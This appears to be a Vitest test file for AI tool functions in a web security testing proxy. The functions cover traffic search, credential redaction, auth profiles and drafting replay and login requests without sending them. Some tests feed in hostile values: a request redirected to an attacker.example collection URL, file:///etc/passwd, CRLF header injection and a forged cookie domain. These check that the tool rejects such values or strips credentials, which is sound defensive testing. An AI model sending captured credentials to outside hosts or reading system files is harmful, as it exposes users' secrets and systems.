import { describe, expect, it, vi } from "vitest";
import { cookiesFromSetCookie, runTool, redactHeaders, tokenFromBody, type ToolContext } from "@/lib/ai-tools";
import { emptyProfiles, type ProfilesDocument } from "@/lib/auth-profiles";
import type { Traffic } from "@/lib/traffic";

const row = (id: number, url: string, extra: Partial<Traffic> = {}): Traffic => ({
  id, apiId: `t${id}`, method: "GET", url, headers: { Authorization: "Bearer secret-token", Accept: "*/*" }, body: "",
  status: 200, statusText: "OK", duration: 5, size: 10, timestamp: `2026-12-07T00:00:0${id}Z`,
  responseHeaders: { "Set-Cookie": "sid=abc" }, responseBody: "x".repeat(7000), ...extra,
});

function context(redact = true): ToolContext {
  return {
    traffic: [row(1, "https://api.example.com/users/1"), row(2, "https://api.example.com/login", { method: "POST", status: 401 }), row(3, "https://cdn.other.net/app.js")],
    sessions: [{ id: 4, name: "users", request: { method: "GET", url: "https://api.example.com/users/2", headers: {}, body: "" } }],
    details: vi.fn(async (r: Traffic) => r),
    workspace: null,
    localRuns: [{ findings: [
      { title: "Missing HSTS", severity: "low", checkId: "security-headers", endpoint: "https://api.example.com/", method: "GET", summary: "s", confidence: "high", status: "open", verification: { outcome: "confirmed" } },
      { title: "SQL injection", severity: "high", checkId: "sqli", endpoint: "https://api.example.com/users", method: "GET", summary: "s", confidence: "medium", status: "open", verification: { outcome: "confirmed" } },
    ] } as never],
    redact,
  };
}

describe("AI tools", () => {
  it("searches History by host, method and status", async () => {
    const { result } = await runTool("search_history", { host: "example.com", method: "post" }, context());
    expect(result).toMatchObject({ total: 1, results: [{ id: "t2", url: "https://api.example.com/login", status: 401 }] });
    const all = (await runTool("search_history", {}, context())).result as { results: { id: string }[] };
    expect(all.results.map((r) => r.id)).toEqual(["t3", "t2", "t1"]);
  });

  it("reads a request with credentials hidden and long bodies cut", async () => {
    const { result } = await runTool("get_request", { id: "t1" }, context());
    const text = JSON.stringify(result);
    expect(text).not.toContain("secret-token");
    expect(text).not.toContain("sid=abc");
    expect(text).toContain("<hidden, 19 characters>");
    expect(text).toContain("1000 more characters");
    const shown = JSON.stringify((await runTool("get_request", { id: "t1" }, context(false))).result);
    expect(shown).toContain("secret-token");
    expect(redactHeaders({ Accept: "a" }, true)).toEqual({ Accept: "a" });
  });

  it("lists Replay tabs and local findings, most severe first", async () => {
    expect((await runTool("list_replay_tabs", {}, context())).result).toEqual({
      tabs: [{ tab_id: 4, name: "users", method: "GET", url: "https://api.example.com/users/2", last_status: null }],
    });
    const { result } = await runTool("list_findings", {}, context());
    expect((result as { findings: { title: string }[] }).findings.map((f) => f.title)).toEqual(["SQL injection", "Missing HSTS"]);
  });

  it("only proposes scans for requests that exist", async () => {
    const proposed = await runTool("propose_scan", { source: "replay", id: "4", mode: "active", reason: "check IDOR" }, context());
    expect(proposed.proposal).toEqual({ source: "replay", id: "4", mode: "active", reason: "check IDOR", label: "GET https://api.example.com/users/2" });
    expect(proposed.result).toMatchObject({ status: "proposed" });
    const missing = await runTool("propose_scan", { source: "history", id: "nope", mode: "passive", reason: "" }, context());
    expect(missing.proposal).toBeUndefined();
    expect(missing.result).toMatchObject({ error: expect.stringContaining("nope") });
  });
});

describe("AI profile tools", () => {
  function withProfiles() {
    const ctx = context();
    let document: ProfilesDocument = emptyProfiles();
    ctx.traffic.push(
      row(7, "https://app.example.com/api/me", { headers: { Authorization: "Bearer alice-token", Cookie: "sid=alice; theme=dark", "X-CSRF-Token": "csrf-a", Accept: "*/*" } }),
      row(8, "https://app.example.com/api/me", { headers: { Cookie: "sid=bob" } }),
      row(9, "https://app.example.com/", { headers: { Accept: "text/html" } }),
    );
    ctx.profiles = { document, update: (change) => { document = change(document); } };
    return { ctx, current: () => document };
  }

  it("creates one profile per account without showing credential values", async () => {
    const { ctx, current } = withProfiles();
    const alice = await runTool("create_profile", { name: "User A (alice)", source: "history", id: "t7", variables: { userId: "42", bad: { x: 1 } } }, ctx);
    const bob = await runTool("create_profile", { name: "User B (bob)", source: "history", id: "t8" }, ctx);
    const text = JSON.stringify([alice.result, bob.result]);
    expect(text).not.toContain("alice-token");
    expect(text).not.toContain("sid=alice");
    expect(alice.result).toMatchObject({ status: "created", profile: { name: "User A (alice)", origins: ["https://app.example.com"], headers: ["Authorization", "X-CSRF-Token"], cookies: ["sid", "theme"], variables: ["userId"] } });

    const [a, b] = current().profiles;
    expect(a!.headers).toEqual({ Authorization: "Bearer alice-token", "X-CSRF-Token": "csrf-a" });
    expect(a!.cookies.map((c) => [c.name, c.value, c.domain, c.secure])).toEqual([["sid", "alice", "app.example.com", true], ["theme", "dark", "app.example.com", true]]);
    expect(a!.variables).toEqual({ userId: "42" });
    expect(b!.cookies.map((c) => c.value)).toEqual(["bob"]);
    expect(a!.id).not.toBe(b!.id);

    const listed = await runTool("list_profiles", {}, ctx);
    expect(JSON.stringify(listed.result)).not.toContain("bob\"");
    expect((listed.result as { profiles: { name: string }[] }).profiles.map((p) => p.name)).toEqual(["User A (alice)", "User B (bob)"]);
  });

  it("updates a profile with the same name and reports missing requests", async () => {
    const { ctx, current } = withProfiles();
    await runTool("create_profile", { name: "Admin", source: "history", id: "t8" }, ctx);
    const again = await runTool("create_profile", { name: "admin", source: "history", id: "t7" }, ctx);
    expect(again.result).toMatchObject({ status: "updated" });
    expect(current().profiles).toHaveLength(1);
    expect(current().profiles[0]!.headers["Authorization"]).toBe("Bearer alice-token");
    const missing = await runTool("create_profile", { name: "X", source: "replay", id: "99" }, ctx);
    expect(missing.result).toMatchObject({ error: expect.stringContaining("99") });
    const none = await runTool("create_profile", { name: "Guest", source: "history", id: "t9" }, ctx);
    expect(JSON.stringify(none.result)).toMatch(/no Authorization header/i);
    expect(await runTool("create_profile", { name: "X", source: "history", id: "t7" }, { ...context(), profiles: null })).toMatchObject({ result: { error: expect.any(String) } });
  });
});

describe("AI login and pasted credentials", () => {
  function setup() {
    const ctx = context();
    let document: ProfilesDocument = emptyProfiles();
    ctx.profiles = { document, update: (change) => { document = change(document); } };
    const tabs: { id: number; name: string; request: { method: string; url: string; headers: Record<string, string>; body: string } }[] = [];
    ctx.addReplayTab = (name, request) => {
      const id = 10 + tabs.length;
      tabs.push({ id, name, request });
      ctx.sessions = [...ctx.sessions, { id, name, request }];
      return id;
    };
    return { ctx, tabs, current: () => document };
  }

  it("drafts one login Replay tab per account without sending it", async () => {
    const { ctx, tabs } = setup();
    const alice = await runTool("propose_login", { profile: "User A", method: "post", url: "https://app.example.com/api/login", headers: { "Content-Type": "application/json", Host: "evil" }, body: '{"email":"a@x.test","password":"pw-a"}' }, ctx);
    const bob = await runTool("propose_login", { profile: "User B", method: "POST", url: "https://app.example.com/api/login", body: "{}" }, ctx);
    expect(alice.login).toEqual({ tabId: 10, profile: "User A", label: "POST https://app.example.com/api/login" });
    expect(bob.login?.tabId).toBe(11);
    expect(alice.result).toMatchObject({ status: "waiting_for_user" });
    expect(tabs[0]!.request).toEqual({ method: "POST", url: "https://app.example.com/api/login", headers: { "Content-Type": "application/json" }, body: '{"email":"a@x.test","password":"pw-a"}' });
    expect((await runTool("propose_login", { profile: "X", method: "POST", url: "file:///etc/passwd" }, ctx)).result).toMatchObject({ error: expect.any(String) });
  });

  it("builds a profile from a sent login tab's cookies and token", async () => {
    const { ctx, current } = setup();
    ctx.sessions = [{
      id: 20, name: "Login",
      request: { method: "POST", url: "https://app.example.com/api/login", headers: {}, body: "" },
      response: { ...row(20, "https://app.example.com/api/login"), headers: {}, responseBody: '{"data":{"accessToken":"eyJhbGciOiJIUzI1NiJ9.e30.sig"}}', setCookies: ["sid=s3cr3t; Path=/; HttpOnly; Secure; SameSite=Lax", "old=x; Max-Age=0"] } as never,
    }];
    const { result } = await runTool("create_profile", { name: "User A", source: "replay", id: "20" }, ctx);
    expect(JSON.stringify(result)).not.toContain("s3cr3t");
    expect(result).toMatchObject({ status: "created", profile: { headers: ["Authorization"], cookies: ["sid"] } });
    const profile = current().profiles[0]!;
    expect(profile.headers).toEqual({ Authorization: "Bearer eyJhbGciOiJIUzI1NiJ9.e30.sig" });
    expect(profile.cookies[0]).toMatchObject({ name: "sid", value: "s3cr3t", httpOnly: true, secure: true, sameSite: "Lax" });
  });

  it("saves credentials the user pasted for an origin", async () => {
    const { ctx, current } = setup();
    const { result } = await runTool("create_profile", { name: "Admin", origin: "https://app.example.com/dashboard", headers: { Authorization: "Bearer pasted", Cookie: "a=1" }, cookies: "b=2" }, ctx);
    expect(result).toMatchObject({ status: "created", profile: { origins: ["https://app.example.com"], headers: ["Authorization"], cookies: ["b", "a"] } });
    expect(current().profiles[0]!.headers).toEqual({ Authorization: "Bearer pasted" });
    expect((await runTool("create_profile", { name: "Nope" }, ctx)).result).toMatchObject({ error: expect.stringContaining("origin") });
  });

  it("parses Set-Cookie attributes and finds tokens in JSON", () => {
    const url = new URL("https://api.app.example.com/login");
    const [cookie] = cookiesFromSetCookie(["t=v; Domain=.app.example.com; Path=/api; Max-Age=60"], url);
    expect(cookie).toMatchObject({ domain: "app.example.com", hostOnly: false, path: "/api" });
    expect(cookiesFromSetCookie(["t=v; Domain=evil.com"], url)[0]).toMatchObject({ domain: "api.app.example.com", hostOnly: true });
    expect(tokenFromBody('{"access_token":"abcdefgh12","token_type":"bearer"}')).toBe("abcdefgh12");
    expect(tokenFromBody('{"ok":true}')).toBeNull();
    expect(tokenFromBody("not json")).toBeNull();
  });
});

describe("AI Replay tools", () => {
  function replayContext() {
    const ctx = context();
    const added: { id: number; name: string; request: Traffic | ToolContext["sessions"][number]["request"] }[] = [];
    const edits: { id: number; change: unknown }[] = [];
    const focus = vi.fn();
    ctx.addReplayTab = (name, request) => {
      added.push({ id: 10 + added.length, name, request });
      return 10 + added.length - 1;
    };
    ctx.editReplayTab = (id, change) => edits.push({ id, change });
    ctx.focusReplayTab = focus;
    return { ctx, added, edits, focus };
  }

  it("copies a History request with its real credentials and applies only the requested changes", async () => {
    const { ctx, added, focus } = replayContext();
    const out = await runTool(
      "create_replay_tab",
      { from_history_id: "t1", name: "IDOR user 2", url: "https://api.example.com/users/2", headers: { Authorization: "<hidden, 19 characters>", "X-Test": "1", Host: "evil" } },
      ctx,
    );
    expect(added[0]).toMatchObject({
      name: "IDOR user 2",
      request: { method: "GET", url: "https://api.example.com/users/2", headers: { Authorization: "Bearer secret-token", Accept: "*/*", "X-Test": "1" } },
    });
    expect(Object.keys(added[0]!.request.headers)).not.toContain("Host");
    expect(focus).toHaveBeenCalledWith(10);
    expect(out.replay).toMatchObject({ tabId: 10, action: "created", changes: ["URL", "added X-Test"] });
    expect(JSON.stringify(out.result)).not.toContain("secret-token");
    expect(out.result).toMatchObject({ status: "created_not_sent" });
  });

  it("drops credentials when a copied request is pointed at another site", async () => {
    const { ctx, added } = replayContext();
    const out = await runTool("create_replay_tab", { from_history_id: "t1", url: "https://attacker.example/collect" }, ctx);
    expect(added[0]!.request.headers).toEqual({ Accept: "*/*" });
    expect(out.replay?.changes.join(" ")).toContain("removed Authorization because the request now goes to another site");
  });

  it("drafts a new request and rejects unsafe input", async () => {
    const { ctx, added } = replayContext();
    await runTool("create_replay_tab", { method: "post", url: "http://127.0.0.1:8080/api", headers: { "Content-Type": "application/json" }, body: "{}" }, ctx);
    expect(added[0]).toMatchObject({ name: "/api", request: { method: "POST", body: "{}" } });
    for (const args of [{}, { url: "file:///etc/passwd" }, { url: "https://a.example/", method: "G T" }, { url: "https://a.example/", headers: { "X-A": "a\r\nInjected: 1" } }])
      expect((await runTool("create_replay_tab", args, ctx)).result).toHaveProperty("error");
    expect(added).toHaveLength(1);
  });

  it("edits an existing tab without sending it", async () => {
    const { ctx, edits, focus } = replayContext();
    ctx.sessions[0]!.request.headers = { Cookie: "sid=real" };
    const out = await runTool(
      "edit_replay_tab",
      { tab_id: 4, method: "DELETE", headers: { Cookie: "<hidden, 8 characters>" }, remove_headers: ["accept"], body: "x", name: "delete user 2" },
      ctx,
    );
    expect(edits).toEqual([{ id: 4, change: { name: "delete user 2", request: { method: "DELETE", url: "https://api.example.com/users/2", headers: { Cookie: "sid=real" }, body: "x" } } }]);
    expect(focus).toHaveBeenCalledWith(4);
    expect(out.result).toMatchObject({ status: "edited_not_sent", changes: ["method DELETE", "body", "name"] });
    expect((await runTool("edit_replay_tab", { tab_id: 99 }, ctx)).result).toHaveProperty("error");
    expect((await runTool("edit_replay_tab", { tab_id: 4 }, ctx)).result).toMatchObject({ status: "unchanged" });
  });
});
